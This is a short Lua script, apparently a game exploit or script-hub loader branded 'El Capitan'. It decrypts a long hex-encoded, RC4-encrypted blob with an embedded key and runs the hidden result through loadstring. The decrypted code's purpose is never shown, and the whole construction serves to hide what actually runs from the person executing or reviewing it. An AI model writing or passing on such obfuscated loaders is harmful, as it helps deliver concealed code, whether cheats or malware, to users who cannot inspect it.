--[[ ⚓ El Capitan on top ]]
local k="898c03d5ae53f6630f6b8bd92f238e1557ed9fa89d89250f97445fd424776f1b"
local d="e117d08c76547aa467f54e0d71417f5b8ee1c603f58a45c5707f501ea14ba3a18bbefee50bddb5b81cac80617850aaeed6e4cd02f7ca694ffddf033e465acfafaeafc3321a6f2ebd1eda6729f8021f42e30f001d3dfde08dc538cc192879ec73fecc9d9ae6d0f1776f30da67fe1643ca68aa1db1f29bf7893fb6de05160893ecb721e59f83e46db553b6423aefc211b91ae92f9352d5e594b60832d9b94ce0e7eda152a05d98312fbef62f5ce4650eff7a9ba4329221f789eb8cc046759cd6be02feb60eeaf2a575d3d96b806bd3844a021013b71f84d55264622715151981a70adbbb990295b6230e4784fff21aa3751e430c6656b4d1f6c0827a80eefedf412713dd7ebbb8e07249e1f1c1b69c2f6f2c02e813495cbef0155cf43ad3c4bf22c9232577da5087116b239a078804e7894a469cc165254bf7220d43ad8a2f0924648d8f5bc4e3012d3edce0"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
